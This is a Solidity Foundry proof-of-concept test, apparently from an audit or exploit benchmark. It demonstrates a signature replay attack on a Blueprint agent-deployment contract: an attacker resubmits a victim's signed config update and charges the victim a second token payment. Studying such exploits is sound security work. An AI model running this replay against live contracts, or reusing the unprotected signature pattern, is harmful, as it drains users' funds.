// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_420_L04_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xB0B;
    uint256 private constant ATTACKER_PK = 0xA11CE;
    uint256 private constant COST = 100e18;
    string private constant SERVER = "app.crestal.network";
    string private constant CONFIG = "config-v1";
    bytes32 private constant PID = keccak256("replay-project-l04");

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _createVictimRequest(address victim) private returns (bytes32 requestID) {
        mockToken.mint(victim, 3 * COST);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 2 * COST);
        vm.prank(victim);
        blueprint.createAgentWithToken(PID, "proposal", workerAddress, "server", address(mockToken));
        requestID = blueprint.getLatestDeploymentRequestID(victim);
    }

    function _signUpdate(uint256 pk, bytes32 pid, string memory config) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, config, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        address victim = vm.addr(VICTIM_PK);
        address attacker = vm.addr(ATTACKER_PK);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        _setupProtocol();
        bytes32 requestID = _createVictimRequest(victim);
        bytes memory sig = _signUpdate(VICTIM_PK, PID, CONFIG);

        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), PID, requestID, CONFIG, sig);
        assertEq(mockToken.balanceOf(victim), 2 * COST, "first update did not charge expected amount");

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), PID, requestID, CONFIG, sig);

        assertEq(mockToken.balanceOf(victim), COST, "replay did not charge victim again");
        assertEq(mockToken.allowance(victim, address(blueprint)), 0, "remaining allowance not consumed");
    }
}
